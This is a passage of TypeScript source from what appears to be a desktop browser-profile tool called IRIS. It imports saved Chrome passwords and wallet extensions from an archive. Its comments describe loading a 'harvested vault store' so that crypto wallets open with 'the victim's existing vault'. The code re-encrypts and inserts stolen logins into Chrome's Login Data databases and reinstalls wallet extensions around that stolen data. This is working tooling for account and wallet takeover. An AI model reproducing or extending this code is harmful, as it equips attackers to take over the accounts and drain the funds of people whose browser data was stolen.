        if (info.changes > 0) imported += info.changes;
      }
    } finally {
      db.close();
    }
    return imported;
  }

  private importPasswords(
    targetDefault: string,
    key: Buffer,
    passwords: any,
    result: BrowserDataImportResult
  ): number {
    if (!Array.isArray(passwords) || passwords.length === 0) return 0;

    // Chrome 127+ keeps most logins in "Login Data For Account" and leaves
    // "Login Data" empty, so both stores have to be updated. Anything not
    // already present is inserted into the local "Login Data" store, which
    // Chrome shows even when the profile is not signed in.
    let imported = 0;
    const chromeNow = (Date.now() + 11644473600000) * 1000;
    const stores: Array<{ db: any; hasRow: any; update: any; insert: any; insertTail: any[] }> = [];
    for (const name of ["Login Data", "Login Data For Account"]) {
      const dbPath = path.join(targetDefault, name);
      if (!fs.existsSync(dbPath)) continue;

      const db = new Database(dbPath);
      const columns = new Set(
        (db.prepare("PRAGMA table_info(logins)").all() as any[]).map((row) => row.name)
      );
      if (!columns.has("origin_url") || !columns.has("username_value") || !columns.has("password_value")) {
        db.close();
        continue;
      }
      const hasRow = db.prepare("SELECT 1 AS found FROM logins WHERE origin_url = ? AND username_value = ? LIMIT 1");
      const update = db.prepare(
        "UPDATE logins SET password_value = ? WHERE origin_url = ? AND username_value = ?"
      );
      let insert: any = null;
      let insertTail: any[] = [];
      if (name === "Login Data" && columns.has("signon_realm")) {
        const required = ["origin_url", "username_value", "password_value", "signon_realm", "date_created"];
        const optional: Array<[string, string, any]> = [
          ["blacklisted_by_user", "0", null],
          ["scheme", "0", null],
          ["date_last_used", "0", null],
          ["date_password_modified", "?", chromeNow],
          ["sharing_notification_displayed", "0", null],
          ["date_last_filled", "0", null],
          ["actor_login_approved", "0", null]
        ];
        const names = [...required];
        const values = ["?", "?", "?", "?", "?"];
        const tail: any[] = [];
        for (const [column, token, value] of optional) {
          if (!columns.has(column)) continue;
          names.push(column);
          values.push(token);
          if (token === "?") tail.push(value);
        }
        insert = db.prepare(
          `INSERT INTO logins (${names.join(", ")}) VALUES (${values.join(", ")})`
        );
        insertTail = tail;
      }
      stores.push({ db, hasRow, update, insert, insertTail });
    }

    try {
      for (const login of passwords) {
        if (!login || login.source === "firefox") continue;
        const password = String(login.password || "");
        if (!password) continue;
        const url = String(login.url || "");
        const user = String(login.user || "");
        const blob = encryptV10(key, Buffer.from(password, "utf8"));

        let touched = 0;
        for (const store of stores) {
          touched += store.update.run(blob, url, user).changes;
        }

        // The account store is only surfaced when the profile is signed in,
        // so always keep a copy in the local store Chrome reads offline.
        const local = stores.find((store) => store.insert);
        if (local && !local.hasRow.get(url, user)) {
          local.insert.run(url, user, blob, url, chromeNow, ...local.insertTail);
          touched += 1;
        }
        if (touched > 0) imported++;
      }
    } finally {
      for (const store of stores) store.db.close();
    }
    return imported;
  }

  private async importExtensions(
    zip: ZipArchive,
    prefix: string,
    profileId: string,
    result: BrowserDataImportResult
  ): Promise<number> {
    const root = `${prefix}data/Extensions/`;
    const ids = new Set<string>();
    for (const entry of zip.entries) {
      const name = entry.name;
      if (!name.startsWith(root)) continue;
      const rest = name.slice(root.length);
      const id = rest.split("/")[0];
      if (id) ids.add(id);
    }

    // Wallets are 50-80 MB, so their code is not copied into the zip. The
    // manifest lists them; IRIS installs them from the Web Store on launch
    // and the harvested vault store supplies the locked wallet data.
    const listed = await readJsonEntry(zip, `${prefix}extensions.json`);
    const walletEntries = (Array.isArray(listed) ? listed : []).filter(
      (item: any) => item && item.wallet && item.id
    );

    if (ids.size === 0 && walletEntries.length === 0) return 0;

    const cacheRoot = path.join(app.getPath("userData"), "extensions", "imported");
    const existing = extensionsRepository.list();
    const existingIds = new Set(existing.map((entry) => entry.id));
    const assignments = new Set(
      extensionsRepository.assignmentsForProfile(profileId).map((row) => row.extension_id)
    );
    const manifestDirs = new Map<string, string>();
    let imported = 0;

    for (const id of ids) {
      const target = path.join(cacheRoot, id, "unpacked");
      fs.rmSync(target, { recursive: true, force: true });
      fs.mkdirSync(target, { recursive: true });

      for (const entry of zip.entries) {
        if (entry.directory) continue;
        const name = entry.name;
        if (!name.startsWith(`${root}${id}/`)) continue;
        const relative = name.slice(`${root}${id}/`.length);
        const destination = path.join(target, ...relative.split("/"));
        fs.mkdirSync(path.dirname(destination), { recursive: true });
        fs.writeFileSync(destination, await zip.read(name));
      }

      const manifestDir = findManifestDir(target);
      if (!manifestDir) {
        result.warnings.push(`Extension ${id} has no manifest.json`);
        continue;
      }
      manifestDirs.set(id, manifestDir);

      let record = existing.find((item) => item.path === manifestDir);
      if (!record) {
        const name = readManifestName(manifestDir) || id;
        const version = (() => {
          try {
            return String(JSON.parse(fs.readFileSync(path.join(manifestDir, "manifest.json"), "utf8")).version || "");
          } catch {
            return "";
          }
        })();
        record = extensionsRepository.create({
          name,
          version,
          source: "folder",
          path: manifestDir,
          url: `https://chromewebstore.google.com/detail/${id}`
        });
        existing.push(record);
      }
      if (!assignments.has(record.id)) {
        assignments.add(record.id);
        imported++;
      }
    }

    // Wallet code that was too large for the archive: install it by Web Store
    // id. Its storage was copied above, so the extension opens locked with the
    // victim's existing vault instead of a fresh "create wallet" screen.
    for (const item of walletEntries) {
      const id = String(item.id);
      result.wallets.push(String(item.name || id));
      const manifestDir = manifestDirs.get(id);
      const extracted =
        (manifestDir ? existing.find((entry) => entry.path === manifestDir) : undefined) ||
        existing.find(
          (entry) =>
            entry.source === "folder" &&
            Boolean(entry.path) &&
            (entry.path === manifestDir || entry.path?.includes(id))
        );
      if (extracted) {
        if (!assignments.has(extracted.id)) {
          assignments.add(extracted.id);
          imported++;
        }
        continue;
      }
      const url = `https://chromewebstore.google.com/detail/${id}`;
      let record = existing.find((entry) => entry.url === url);
      if (!record) {
        try {
          record = extensionsRepository.create({
            name: String(item.name || id),
            version: String(item.version || ""),
            source: "webstore",
            url
          });
          existing.push(record);
          existingIds.add(record.id);
        } catch {
          continue;
        }
      }
      if (!existingIds.has(record.id)) existingIds.add(record.id);
      if (!assignments.has(record.id)) {
        assignments.add(record.id);
        imported++;
      }
    }

    if (assignments.size > 0) {
      extensionsRepository.setAssignments(profileId, Array.from(assignments));
    }
    return imported;
  }
}
